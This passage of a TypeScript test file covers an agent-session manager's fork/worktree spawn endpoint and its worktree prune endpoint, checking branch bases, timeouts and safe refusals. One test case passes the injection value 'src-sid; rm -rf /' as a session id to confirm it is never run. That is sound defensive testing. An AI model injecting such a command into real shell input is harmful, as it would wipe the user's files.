      it("numbers a second fork of the same branch", async () => {
        const repo = fixtureRepo();
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, repo);
        const { restore } = withTmuxOnly();
        try {
          const first = await internals.handleRequest(
            spawnRequest({ fork: source.id, worktree: {}, detach: true }),
          );
          const second = await internals.handleRequest(
            spawnRequest({ fork: source.id, worktree: {}, detach: true }),
          );

          expect(first.status).toBe(200);
          expect(second.status).toBe(200);
          const names = await Promise.all(
            [first, second].map(async (res) => {
              const body = (await res.json()) as { worktree: { name: string } };
              return body.worktree.name;
            }),
          );
          expect(names[0]).toBe(`${defaultBranch(repo)}-fork`);
          expect(names[1]).toBe(`${defaultBranch(repo)}-fork-2`);
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });

      // An explicit name is a request for THAT worktree, on a fork as on any
      // other spawn: the second one opens the first, it does not number past.
      it("keeps create-or-open for an explicit name", async () => {
        const repo = fixtureRepo();
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, repo);
        const { restore } = withTmuxOnly();
        try {
          await internals.handleRequest(
            spawnRequest({
              fork: source.id,
              worktree: { name: "forked" },
              detach: true,
            }),
          );
          const again = await internals.handleRequest(
            spawnRequest({
              fork: source.id,
              worktree: { name: "forked" },
              detach: true,
            }),
          );

          expect(again.status).toBe(200);
          const body = (await again.json()) as {
            worktree: { name: string; created: boolean };
          };
          expect(body.worktree).toMatchObject({
            name: "forked",
            created: false,
          });
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });

      // The commits the conversation was written against live on the SOURCE's
      // branch. `resolveBase`'s default is the main checkout's, which for a
      // fork out of a linked worktree is a different history entirely.
      it("cuts the branch from the source checkout, not the main one", async () => {
        const repo = fixtureRepo();
        const linked = join(repo, "trees", "feature");
        fixtureGit(repo, "worktree", "add", "-q", "-b", "feature", linked);
        fixtureGit(linked, "commit", "-q", "--allow-empty", "-m", "only-here");
        const expected = gitOut(linked, ["rev-parse", "HEAD"]);
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, linked);
        const { restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({ fork: source.id, worktree: {}, detach: true }),
          );

          expect(res.status).toBe(200);
          const body = (await res.json()) as {
            worktree: { name: string; path: string; base?: string };
          };
          expect(body.worktree.name).toBe("feature-fork");
          expect(body.worktree.base).toBe("feature");
          expect(gitOut(body.worktree.path, ["rev-parse", "HEAD"])).toBe(
            expected,
          );
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });

      // A git lookup that timed out is cached so the rows that show it stop
      // waiting on it, but it is no answer about the checkout: a fork that
      // read it as "not a repository" cut from the MAIN checkout's branch.
      describe("after the source's git lookup timed out", () => {
        function linkedSource() {
          const repo = fixtureRepo();
          const linked = join(repo, "trees", "feature");
          fixtureGit(repo, "worktree", "add", "-q", "-b", "feature", linked);
          fixtureGit(
            linked,
            "commit",
            "-q",
            "--allow-empty",
            "-m",
            "only-here",
          );
          const { manager, internals } = serverForAgents([forkAgent]);
          const source = sourceIn(manager, linked);
          const realRead = internals.readGitInfo.bind(internals);
          return { repo, linked, internals, source, realRead };
        }

        /** Let the source's lookup time out once, as display enrichment
         *  would, leaving that outcome in the cache. */
        async function timeOutOnce(
          internals: ServerInternals,
          linked: string,
          realRead: ServerInternals["readGitInfo"],
        ) {
          // Creating the source enriched it already: let that lookup land,
          // then forget it, so the timeout is what the cache holds.
          await internals.getGitInfo(linked);
          internals.gitInfoCache.delete(linked);
          const timeout = internals.gitInfoTimeoutMs;
          internals.gitInfoTimeoutMs = 25;
          internals.readGitInfo = (cwd, signal) =>
            cwd === linked ? unansweredRead(signal) : realRead(cwd, signal);
          expect((await internals.getGitInfo(linked)).mainRepoRoot).toBeNull();
          internals.gitInfoTimeoutMs = timeout;
          internals.readGitInfo = realRead;
        }

        it("asks git again once it answers, and cuts from the source checkout", async () => {
          const { repo, linked, internals, source, realRead } = linkedSource();
          const expected = gitOut(linked, ["rev-parse", "HEAD"]);
          await timeOutOnce(internals, linked, realRead);
          const { restore } = withTmuxOnly();
          try {
            const res = await internals.handleRequest(
              spawnRequest({
                fork: source.id,
                cwd: repo,
                worktree: {},
                detach: true,
              }),
            );

            expect(res.status).toBe(200);
            const body = (await res.json()) as {
              worktree: { path: string; base?: string };
            };
            expect(gitOut(body.worktree.path, ["rev-parse", "HEAD"])).toBe(
              expected,
            );
          } finally {
            restore();
            rmSync(repo, { recursive: true, force: true });
          }
        });

        // A `{path}` template skips the destination check above, so this is
        // the base choice itself: the cached timeout read as "not this repo"
        // and the fork was cut from the main checkout.
        it("cuts a {path} fork from the source checkout once git answers", async () => {
          const repo = fixtureRepo();
          const linked = join(repo, "trees", "feature");
          fixtureGit(repo, "worktree", "add", "-q", "-b", "feature", linked);
          fixtureGit(
            linked,
            "commit",
            "-q",
            "--allow-empty",
            "-m",
            "only-here",
          );
          const expected = gitOut(linked, ["rev-parse", "HEAD"]);
          const { manager, internals } = serverForAgents([pathForkAgent]);
          const source = manager.createPaneTrackedSession({
            agentType: "pathy",
            paneId: "%3",
            cwd: linked,
            pid: 4242,
            nativeSessionId: "src-sid",
          });
          const { cleanup } = transcriptFor(manager, source.id);
          await timeOutOnce(
            internals,
            linked,
            internals.readGitInfo.bind(internals),
          );
          const { restore } = withTmuxOnly();
          try {
            const res = await internals.handleRequest(
              spawnRequest({
                fork: source.id,
                cwd: repo,
                worktree: {},
                detach: true,
              }),
            );

            expect(res.status).toBe(200);
            const body = (await res.json()) as {
              worktree: { path: string; base?: string };
            };
            expect(body.worktree.base).toBe("feature");
            expect(gitOut(body.worktree.path, ["rev-parse", "HEAD"])).toBe(
              expected,
            );
          } finally {
            restore();
            cleanup();
            rmSync(repo, { recursive: true, force: true });
          }
        });

        it("refuses while git still does not answer, creating nothing", async () => {
          const { repo, linked, internals, source, realRead } = linkedSource();
          await timeOutOnce(internals, linked, realRead);
          internals.gitInfoTimeoutMs = 25;
          internals.readGitInfo = (cwd, signal) =>
            cwd === linked ? unansweredRead(signal) : realRead(cwd, signal);
          const { argv, restore } = withTmuxOnly();
          try {
            const res = await internals.handleRequest(
              spawnRequest({
                fork: source.id,
                cwd: repo,
                worktree: {},
                detach: true,
              }),
            );

            expect(res.status).toBe(400);
            const { error } = (await res.json()) as { error: string };
            expect(error).toContain("git did not answer");
            expect(error).toContain(linked);
            expect(existsSync(join(repo, ".claude", "worktrees"))).toBe(false);
            expect(argv).toHaveLength(0);
          } finally {
            restore();
            rmSync(repo, { recursive: true, force: true });
          }
        });

        // Not a timeout: git could not be started at all (out of processes,
        // a vanished binary). That is no answer either, and read as "not a
        // repository" it cut a `{path}` fork from the main checkout.
        it("refuses a {path} fork when git cannot be run for the source, creating nothing", async () => {
          const repo = fixtureRepo();
          const linked = join(repo, "trees", "feature");
          fixtureGit(repo, "worktree", "add", "-q", "-b", "feature", linked);
          const { manager, internals } = serverForAgents([pathForkAgent]);
          const source = manager.createPaneTrackedSession({
            agentType: "pathy",
            paneId: "%3",
            cwd: linked,
            pid: 4242,
            nativeSessionId: "src-sid",
          });
          const { cleanup } = transcriptFor(manager, source.id);
          await internals.getGitInfo(linked);
          internals.gitInfoCache.delete(linked);
          const realRead = internals.readGitInfo.bind(internals);
          internals.readGitInfo = (cwd, signal) =>
            cwd === linked
              ? Promise.reject(new Error("spawn failed"))
              : realRead(cwd, signal);
          const { argv, restore } = withTmuxOnly();
          try {
            const res = await internals.handleRequest(
              spawnRequest({
                fork: source.id,
                cwd: repo,
                worktree: {},
                detach: true,
              }),
            );

            expect(res.status).toBe(400);
            const { error } = (await res.json()) as { error: string };
            expect(error).toContain("git could not be run");
            expect(error).toContain(linked);
            expect(existsSync(join(repo, ".claude", "worktrees"))).toBe(false);
            expect(argv).toHaveLength(0);
          } finally {
            restore();
            cleanup();
            rmSync(repo, { recursive: true, force: true });
          }
        });

        // git places the source in this repository but cannot read its
        // HEAD. With a name given there is nothing left to derive, and the
        // fork used to go ahead from the main checkout's branch, missing
        // every commit the conversation was written against.
        it.skipIf(process.getuid?.() === 0)(
          "refuses a same-repo fork whose source HEAD git cannot read, even when named",
          async () => {
            const { repo, linked, internals, source } = linkedSource();
            await internals.getGitInfo(linked);
            const { argv, restore } = withTmuxOnly();
            chmodSync(linked, 0o000);
            try {
              const res = await internals.handleRequest(
                spawnRequest({
                  fork: source.id,
                  cwd: repo,
                  worktree: { name: "named-fork" },
                  detach: true,
                }),
              );

              expect(res.status).toBe(400);
              const { error } = (await res.json()) as { error: string };
              expect(error).toContain("HEAD");
              expect(error).toContain(linked);
              expect(existsSync(join(repo, ".claude", "worktrees"))).toBe(
                false,
              );
              expect(argv).toHaveLength(0);
            } finally {
              chmodSync(linked, 0o755);
              restore();
              rmSync(repo, { recursive: true, force: true });
            }
          },
        );
      });

      it("still lets an explicit base win", async () => {
        const repo = fixtureRepo();
        const trunk = defaultBranch(repo);
        const expected = gitOut(repo, ["rev-parse", "HEAD"]);
        fixtureGit(repo, "checkout", "-q", "-b", "feature");
        fixtureGit(repo, "commit", "-q", "--allow-empty", "-m", "later");
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, repo);
        const { restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({
              fork: source.id,
              worktree: { base: trunk },
              detach: true,
            }),
          );

          expect(res.status).toBe(200);
          const body = (await res.json()) as {
            worktree: { path: string; base?: string };
          };
          expect(body.worktree.base).toBe(trunk);
          expect(gitOut(body.worktree.path, ["rev-parse", "HEAD"])).toBe(
            expected,
          );
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });

      // A fork leaves the original running, and the checkout a move empties
      // is the one it is running in.
      it("refuses to move the changes with it, creating nothing", async () => {
        const repo = fixtureRepo();
        writeFileSync(join(repo, "dirty.txt"), "work in progress\n");
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, repo);
        const { argv, restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({
              fork: source.id,
              worktree: { withChanges: true },
              detach: true,
            }),
          );

          expect(res.status).toBe(400);
          const { error } = (await res.json()) as { error: string };
          expect(error).toContain("withChanges");
          expect(error).toContain("still running");
          // Refused before the first side effect: no worktree, no pane, and
          // the work still where the user left it rather than in a stash.
          expect(existsSync(join(repo, ".claude", "worktrees"))).toBe(false);
          expect(argv).toHaveLength(0);
          expect(gitOut(repo, ["status", "--porcelain"])).toContain(
            "dirty.txt",
          );
          // Untouched means untouched: the move's very first step is a stash,
          // so an empty stack is what says the refusal landed before it and
          // not somewhere in the middle with a rollback behind it.
          expect(gitOut(repo, ["stash", "list"])).toBe("");
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });

      /**
       * The shipping template shape, `{path}`, all the way through a created
       * worktree. Everything above drives the `{id}` form, which is the one
       * whose destination is guarded; this is the one Claude actually uses,
       * and it resumes from anywhere, so nothing about the worktree is
       * allowed to disturb the transcript it resumes from.
       */
      it("starts a {path} fork inside the worktree it creates", async () => {
        const repo = fixtureRepo();
        fixtureGit(repo, "checkout", "-q", "-b", "feature");
        const { manager, internals } = serverForAgents([pathForkAgent]);
        const source = manager.createPaneTrackedSession({
          agentType: "pathy",
          paneId: "%3",
          cwd: repo,
          pid: 4242,
          nativeSessionId: "src-sid",
        });
        const transcript = transcriptFor(manager, source.id);
        const { argv, restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({ fork: source.id, worktree: {}, detach: true }),
          );

          expect(res.status).toBe(200);
          const body = (await res.json()) as {
            worktree: { name: string; path: string; created: boolean };
          };
          expect(body.worktree).toMatchObject({
            name: "feature-fork",
            path: join(repo, ".claude", "worktrees", "feature-fork"),
            created: true,
          });
          expect(argv[0]).toContain(body.worktree.path);
          // The transcript is the source's, in the source's directory: a
          // `{path}` resume does not follow the pane into the new checkout.
          expect(argv[1]?.[4]).toBe(
            `pathy --resume '${transcript.path}' --fork-session`,
          );
        } finally {
          restore();
          transcript.cleanup();
          rmSync(repo, { recursive: true, force: true });
        }
      });

      /**
       * Whether the source's branch is taken as the base is gated on the two
       * checkouts sharing a repository, and only a `{path}` fork can put them
       * in different ones (the `{id}` form's destination guard refuses that
       * outright). Both directions, because the gate is invisible from
       * either one alone: same-repo passes with or without it, and cross-repo
       * without it asks THIS repo to cut from a ref that lives in another.
       */
      describe("basing on the source's branch", () => {
        /**
         * A `{path}` fork whose source sits on `source-side` in a LINKED
         * worktree, one commit ahead of the main checkout.
         *
         * Linked rather than the main checkout itself, so that "the source's
         * branch" and "`resolveBase`'s default" are different answers. With
         * the source on the main checkout the two coincide and the same-repo
         * assertion below would hold whether or not the base was taken.
         */
        function pathSource() {
          const repo = fixtureRepo();
          const linked = join(repo, "trees", "source-side");
          fixtureGit(
            repo,
            "worktree",
            "add",
            "-q",
            "-b",
            "source-side",
            linked,
          );
          fixtureGit(
            linked,
            "commit",
            "-q",
            "--allow-empty",
            "-m",
            "only-here",
          );
          const { manager, internals } = serverForAgents([pathForkAgent]);
          const source = manager.createPaneTrackedSession({
            agentType: "pathy",
            paneId: "%3",
            cwd: linked,
            pid: 4242,
            nativeSessionId: "src-sid",
          });
          return {
            repo,
            linked,
            internals,
            source,
            ...transcriptFor(manager, source.id),
          };
        }

        it("takes it when the destination is the same repository", async () => {
          const { repo, linked, internals, source, cleanup } = pathSource();
          const expected = gitOut(linked, ["rev-parse", "HEAD"]);
          // The commit that only exists on the source's branch is the whole
          // point: cutting from the main checkout would start the continued
          // conversation on history it was never written against.
          expect(gitOut(repo, ["rev-parse", "HEAD"])).not.toBe(expected);
          const { restore } = withTmuxOnly();
          try {
            const res = await internals.handleRequest(
              spawnRequest({ fork: source.id, worktree: {}, detach: true }),
            );

            expect(res.status).toBe(200);
            const body = (await res.json()) as {
              worktree: { name: string; path: string; base?: string };
            };
            expect(body.worktree.name).toBe("source-side-fork");
            expect(body.worktree.base).toBe("source-side");
            expect(gitOut(body.worktree.path, ["rev-parse", "HEAD"])).toBe(
              expected,
            );
          } finally {
            restore();
            cleanup();
            rmSync(repo, { recursive: true, force: true });
          }
        });

        // The name is a label and travels; the base is a ref and does not.
        it("leaves it alone when the destination is another repository", async () => {
          const { repo, internals, source, cleanup } = pathSource();
          const destination = fixtureRepo();
          const trunk = defaultBranch(destination);
          const expected = gitOut(destination, ["rev-parse", "HEAD"]);
          const { restore } = withTmuxOnly();
          try {
            const res = await internals.handleRequest(
              spawnRequest({
                fork: source.id,
                cwd: destination,
                worktree: {},
                detach: true,
              }),
            );

            expect(res.status).toBe(200);
            const body = (await res.json()) as {
              worktree: { name: string; path: string; base?: string };
            };
            expect(body.worktree.name).toBe("source-side-fork");
            expect(body.worktree.path).toBe(
              join(destination, ".claude", "worktrees", "source-side-fork"),
            );
            expect(body.worktree.base).toBe(trunk);
            expect(gitOut(body.worktree.path, ["rev-parse", "HEAD"])).toBe(
              expected,
            );
          } finally {
            restore();
            cleanup();
            rmSync(destination, { recursive: true, force: true });
            rmSync(repo, { recursive: true, force: true });
          }
        });
      });

      /**
       * When the name cannot be derived at all. The generic refusal for a
       * nameless worktree advises passing a name "or giving a prompt to
       * derive it from", and half of that is impossible here: a fork with a
       * prompt is refused outright by `resolveForkSource`. Both ways of
       * getting here are covered, because they are different code paths —
       * a branch that slugifies to nothing, and a HEAD that reads as null.
       */
      describe("with no derivable name", () => {
        function expectNamingRefusal(error: string): void {
          expect(error).toContain("Cannot derive a worktree name");
          expect(error).toContain("--worktree");
          expect(error).toContain("Name row");
          // The advice a fork cannot take.
          expect(error).not.toContain("give a prompt");
        }

        it("refuses a source branch with nothing usable in it", async () => {
          const repo = fixtureRepo();
          fixtureGit(repo, "checkout", "-q", "-b", "日本語");
          const { manager, internals } = serverForAgents([forkAgent]);
          const source = sourceIn(manager, repo);
          const { argv, restore } = withTmuxOnly();
          try {
            const res = await internals.handleRequest(
              spawnRequest({ fork: source.id, worktree: {}, detach: true }),
            );

            expect(res.status).toBe(400);
            const { error } = (await res.json()) as { error: string };
            expectNamingRefusal(error);
            expect(existsSync(join(repo, ".claude", "worktrees"))).toBe(false);
            expect(argv).toHaveLength(0);
          } finally {
            restore();
            rmSync(repo, { recursive: true, force: true });
          }
        });

        /**
         * The other path to the same place: `readCheckoutHead` answering
         * null. It takes a `{path}` fork to reach, and that is not a
         * contrivance — an unborn source is the ONLY shape that gets here,
         * since a repo with no commits reports no root at all and an id-form
         * fork out of one is refused by the destination guard first.
         */
        it("refuses a source whose HEAD is unborn", async () => {
          const unborn = realpathSync(
            mkdtempSync(join(tmpdir(), "ccmux-unborn-")),
          );
          Bun.spawnSync(["git", "init", "-q", unborn], { env: fixtureEnv });
          const repo = fixtureRepo();
          const { manager, internals } = serverForAgents([pathForkAgent]);
          const source = manager.createPaneTrackedSession({
            agentType: "pathy",
            paneId: "%3",
            cwd: unborn,
            pid: 4242,
            nativeSessionId: "src-sid",
          });
          const transcript = transcriptFor(manager, source.id);
          const { argv, restore } = withTmuxOnly();
          try {
            const res = await internals.handleRequest(
              spawnRequest({
                fork: source.id,
                cwd: repo,
                worktree: {},
                detach: true,
              }),
            );

            expect(res.status).toBe(400);
            const { error } = (await res.json()) as { error: string };
            expectNamingRefusal(error);
            expect(existsSync(join(repo, ".claude", "worktrees"))).toBe(false);
            expect(argv).toHaveLength(0);
          } finally {
            restore();
            transcript.cleanup();
            rmSync(unborn, { recursive: true, force: true });
            rmSync(repo, { recursive: true, force: true });
          }
        });

        // The refusal is about the DERIVED name only: a name the user typed
        // is one nothing has to be derived from.
        it("still accepts an explicit name for the same source", async () => {
          const repo = fixtureRepo();
          fixtureGit(repo, "checkout", "-q", "-b", "日本語");
          const { manager, internals } = serverForAgents([forkAgent]);
          const source = sourceIn(manager, repo);
          const { restore } = withTmuxOnly();
          try {
            const res = await internals.handleRequest(
              spawnRequest({
                fork: source.id,
                worktree: { name: "mine" },
                detach: true,
              }),
            );

            expect(res.status).toBe(200);
            const body = (await res.json()) as { worktree: { name: string } };
            expect(body.worktree.name).toBe("mine");
          } finally {
            restore();
            rmSync(repo, { recursive: true, force: true });
          }
        });
      });

      /**
       * The worktree is created BEFORE the pane, and a failure after that
       * point is not rolled back. "Spawn failed" reads as "nothing happened",
       * so the checkout and branch the user now owns have to be named in the
       * error itself — there is nowhere else for them to appear.
       */
      it("names the worktree it left behind when tmux fails", async () => {
        const repo = fixtureRepo();
        fixtureGit(repo, "checkout", "-q", "-b", "feature");
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, repo);
        const original = Bun.spawn;
        Bun.spawn = ((spawned: string[], opts?: unknown) => {
          if (spawned[0] !== "tmux") {
            return (original as (a: string[], b?: unknown) => unknown)(
              spawned,
              opts,
            );
          }
          return {
            exited: Promise.resolve(1),
            stdout: new Blob([""]).stream(),
            stderr: new Blob([
              "no server running on /tmp/tmux-0/default",
            ]).stream(),
          };
        }) as unknown as typeof Bun.spawn;
        try {
          const res = await internals.handleRequest(
            spawnRequest({ fork: source.id, worktree: {}, detach: true }),
          );

          expect(res.status).toBe(500);
          const { error } = (await res.json()) as { error: string };
          expect(error).toContain("tmux new-window failed");
          const path = join(repo, ".claude", "worktrees", "feature-fork");
          expect(error).toContain(path);
          expect(error).toContain("left in place");
          // And it really is there, which is what makes the note worth
          // printing rather than a description of a directory that was
          // cleaned up on the way out.
          expect(existsSync(join(path, ".git"))).toBe(true);
        } finally {
          Bun.spawn = original;
          rmSync(repo, { recursive: true, force: true });
        }
      });

      // A detached source answers the literal "HEAD" to `--abbrev-ref`, which
      // the main checkout would resolve to its own head.
      it("uses the sha when the source is on a detached HEAD", async () => {
        const repo = fixtureRepo();
        const sha = gitOut(repo, ["rev-parse", "HEAD"]);
        fixtureGit(repo, "checkout", "-q", "--detach");
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, repo);
        const { restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({ fork: source.id, worktree: {}, detach: true }),
          );

          expect(res.status).toBe(200);
          const body = (await res.json()) as {
            worktree: { name: string; base?: string };
          };
          expect(body.worktree.name).toBe(`${sha.slice(0, 12)}-fork`);
          expect(body.worktree.base).toBe(sha);
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });
    });

    it("refuses a paneless background row daemon-side too", async () => {
      // The picker hides Fork for these, but that is a DISPLAY gate. Verified
      // by review that a hand-rolled request reached tmux and spawned a
      // window, so the refusal has to be here as well.
      const { manager, internals } = serverForAgents([forkAgent]);
      const bg = manager.createBackgroundSession({
        daemonShort: "bgabc123",
        pid: 4242,
        cwd,
        nativeSessionId: "bgnative-1",
        logPath: null,
        version: null,
        status: "idle",
        attentionType: null,
        pendingTool: null,
        lastPrompt: null,
        lastActivityAt: null,
      });
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: bg.id, detach: true }),
        );
        expect(res.status).toBe(400);
        expect(((await res.json()) as { error: string }).error).toContain(
          "background agent",
        );
        expect(argv).toHaveLength(0);
      } finally {
        restore();
      }
    });

    it("accepts a pane-tracked id the strict pattern would have rejected", async () => {
      // `body.fork` is a LOOKUP KEY, not a value reaching a shell. A custom
      // agent named `my.agent` yields the id `my.agent_pane3`, which the old
      // NATIVE_SESSION_ID_PATTERN check refused — making every row of that
      // agent unforkable no matter how it was configured.
      const dotted: AgentDef = {
        ...forkAgent,
        name: "my.agent",
        executable: "my-agent",
      };
      const { manager, internals } = serverForAgents([dotted]);
      const source = manager.createPaneTrackedSession({
        agentType: "my.agent",
        paneId: "%3",
        cwd,
        pid: 4242,
        nativeSessionId: "src-sid",
      });
      expect(source.id).toContain(".");
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id, detach: true }),
        );
        expect(res.status).toBe(200);
        expect(argv[1]?.[4]).toBe("my-agent --resume src-sid --fork-session");
      } finally {
        restore();
      }
    });

    it("treats an explicitly null resume/prompt as absent", async () => {
      // A client that serializes omitted fields as null could otherwise never
      // fork; null means absent everywhere else in this route.
      const { manager, internals } = serverForAgents([forkAgent]);
      const source = trackedSession(manager, "forky");
      const { restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({
            fork: source.id,
            resume: null,
            prompt: null,
            detach: true,
          }),
        );
        expect(res.status).toBe(200);
      } finally {
        restore();
      }
    });

    it("refuses an unknown session, a malformed id, and combinations", async () => {
      const { manager, internals } = serverForAgents([forkAgent]);
      const source = trackedSession(manager, "forky");
      const { argv, restore } = withTmuxRecorder();
      try {
        // The expected message is pinned per case. Asserting only the status
        // would let the security case pass while 400ing for some unrelated
        // reason, which is the one rejection here that must not drift.
        const cases: { body: Record<string, unknown>; expect: string }[] = [
          { body: { fork: "nope" }, expect: "Unknown session to fork" },
          // Anything the shell could act on is rejected before it is ever
          // interpolated into a command.
          // A shell-shaped id is no longer rejected on SHAPE: `fork` is a
          // lookup key, compared against ids ccmux itself minted and never
          // interpolated into a command, so it simply matches nothing. What
          // reaches the shell is the resolved `nativeSessionId`, which the
          // builder pattern-checks (see spawn-command.test.ts).
          {
            body: { fork: "src-sid; rm -rf /" },
            expect: "Unknown session to fork",
          },
          { body: { fork: 42 }, expect: "Invalid 'fork' field" },
          { body: { fork: "" }, expect: "Invalid 'fork' field" },
          { body: { fork: "a b" }, expect: "Invalid 'fork' field" },
          // Each of these builds its own command; honoring one and dropping
          // the other silently would be worse than refusing.
          {
            body: { fork: source.id, resume: "other-sid" },
            expect: "Cannot combine 'fork'",
          },
          {
            body: { fork: source.id, prompt: "hi" },
            expect: "Cannot combine 'fork'",
          },
        ];
        for (const { body, expect: expected } of cases) {
          const res = await internals.handleRequest(spawnRequest(body));
          expect(res.status).toBe(400);
          const { error } = (await res.json()) as { error: string };
          expect(`${JSON.stringify(body)} -> ${error}`).toContain(expected);
        }
        expect(argv).toHaveLength(0);
      } finally {
        restore();
      }
    });
  });
});

/**
 * Worktree prune endpoints.
 *
 * The property under test is the one the design leans on hardest and the one
 * prose alone cannot guarantee: `POST /worktrees/prune` takes PATHS, re-scans
 * in this process, and refuses anything the fresh scan does not currently
 * classify as removable. Without that, a stale client list is a delete
 * primitive.
 */
describe("worktree prune endpoints", () => {
  let root: string;

  function makePruneFixture(): { repo: string; worktree: string } {
    root = mkdtempSync(join(realpathSync(tmpdir()), "ccmux-prune-endpoint-"));
    const repo = join(root, "repo");
    mkdirSync(repo, { recursive: true });
    runFixtureGit(root, "init", "--initial-branch=main", repo);
    writeFileSync(join(repo, "README.md"), "hi\n");
    runFixtureGit(repo, "add", "README.md");
    runFixtureGit(repo, "commit", "-m", "init");
    const worktree = join(root, "wt");
    runFixtureGit(repo, "worktree", "add", "-b", "feat/done", worktree, "main");
    writeFileSync(join(worktree, "a.txt"), "a\n");
    runFixtureGit(worktree, "add", "-A");
    runFixtureGit(worktree, "commit", "-m", "work");
    runFixtureGit(repo, "merge", "--no-ff", "-m", "merge", "feat/done");
    return { repo, worktree };
  }

  /** A server whose session list puts one session inside `cwd`. */
  function serverFor(cwd: string) {
    const ctx = createServer();
    ctx.manager.createPaneTrackedSession({
      agentType: "claude",
      paneId: "%1",
      cwd,
      pid: null,
    });
    return ctx;
  }

  afterEach(() => {
    if (root) rmSync(root, { recursive: true, force: true });
  });

  async function post(
    internals: ServerInternals,
    body: unknown,
  ): Promise<Response> {
    return internals.handleRequest(
      new Request("http://127.0.0.1:2269/worktrees/prune", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
      }),
    );
  }

  it("lists a merged worktree as a candidate", async () => {
    const { repo, worktree } = makePruneFixture();
    const { internals } = serverFor(repo);

    const res = await internals.handleRequest(
      new Request("http://127.0.0.1:2269/worktrees/prune-candidates"),
    );
    const body = (await res.json()) as { candidates: Array<{ path: string }> };

    expect(res.status).toBe(200);
    expect(body.candidates.map((c) => c.path)).toContain(
      realpathSync(worktree),
    );
  });

  // The core guarantee: a path the fresh scan does not classify is refused,
  // not removed. This covers a stale client list, a replayed request, and a
  // hand-written POST naming something outside the candidate set.
  it("rejects a path the fresh scan does not classify as removable", async () => {
    const { repo } = makePruneFixture();
    const { internals } = serverFor(repo);
    const outsider = join(root, "not-a-candidate");
    mkdirSync(outsider, { recursive: true });

    const res = await post(internals, { paths: [outsider] });
    const body = (await res.json()) as { error: string };

    expect(res.status).toBe(409);
    expect(body.error).toContain("Not currently removable");
    // And it is still there.
    expect(existsSync(outsider)).toBe(true);
  });

  it("rejects the main checkout even though a session lives there", async () => {
    const { repo } = makePruneFixture();
    const { internals } = serverFor(repo);

    const res = await post(internals, { paths: [repo] });

    expect(res.status).toBe(409);
    expect(existsSync(repo)).toBe(true);
  });

  it("refuses an empty selection", async () => {
    const { repo } = makePruneFixture();
    const { internals } = serverFor(repo);

    const res = await post(internals, { paths: [] });
    const body = (await res.json()) as { error: string };

    expect(res.status).toBe(400);
    expect(body.error).toContain("No worktrees selected");
  });

  // Validated like the spawn endpoint's own pane ids rather than accepted as
  // any string: a malformed value can never match a pane, so passing it on
  // would silently drop the exemption it was sent to request.
  it("rejects a malformed callerPane instead of ignoring it", async () => {
    const { repo, worktree } = makePruneFixture();
    const { internals } = serverFor(repo);

    const res = await post(internals, {
      paths: [worktree],
      callerPane: "not-a-pane",
    });
    const body = (await res.json()) as { error: string };

    expect(res.status).toBe(400);
    expect(body.error).toContain("callerPane");
    expect(existsSync(worktree)).toBe(true);
  });

  it("refuses a dirty worktree that carries no opt-in, and keeps it on disk", async () => {
    const { repo, worktree } = makePruneFixture();
    writeFileSync(join(worktree, "uncommitted.txt"), "work\n");
    const { internals } = serverFor(repo);

    const res = await post(internals, { paths: [worktree] });
    const body = (await res.json()) as {
      outcomes: Array<{ removed: boolean; error?: string }>;
    };

    expect(res.status).toBe(200);
    expect(body.outcomes[0].removed).toBe(false);
    expect(body.outcomes[0].error).toContain("not opted in");
    expect(existsSync(worktree)).toBe(true);
  });

  it("removes a dirty worktree once its path carries the opt-in", async () => {
    const { repo, worktree } = makePruneFixture();
    writeFileSync(join(worktree, "uncommitted.txt"), "work\n");
    const { internals } = serverFor(repo);

    const res = await post(internals, {
      paths: [worktree],
      allowDirty: [worktree],
    });
    const body = (await res.json()) as {
      outcomes: Array<{ removed: boolean }>;
    };

    expect(body.outcomes[0].removed).toBe(true);
    expect(existsSync(worktree)).toBe(false);
  });

  it("changes nothing under dryRun", async () => {
    const { repo, worktree } = makePruneFixture();
    const { internals } = serverFor(repo);

    const res = await post(internals, { paths: [worktree], dryRun: true });
    const body = (await res.json()) as { dryRun: boolean };

    expect(body.dryRun).toBe(true);
    expect(existsSync(worktree)).toBe(true);
  });

  // Duplicate spellings of one worktree used to produce several outcomes for
  // the same directory, and branch deletion always resolved the first, so a
  // successful run rendered as a wall of errors.
  it("collapses duplicate and aliased spellings of one path", async () => {
    const { repo, worktree } = makePruneFixture();
    const { internals } = serverFor(repo);

    const res = await post(internals, {
      paths: [worktree, worktree, `${worktree}/`],
    });
    const body = (await res.json()) as { outcomes: unknown[] };

    expect(body.outcomes).toHaveLength(1);
  });

  /**
   * O7: `MAX_PRUNE_PATHS` (500 in server.ts) used to silently `break` once
   * the de-duplicated set hit the cap, dropping the remainder with no error
   * and no field saying anything was dropped. It now rejects the request
   * outright, for both `paths` and `allowDirty` (a silently dropped opt-in
   * fails closed but is exactly as silent as a dropped path).
   */
  it("rejects a path list over the cap and names the cap", async () => {
    const { repo } = makePruneFixture();
    const { internals } = serverFor(repo);
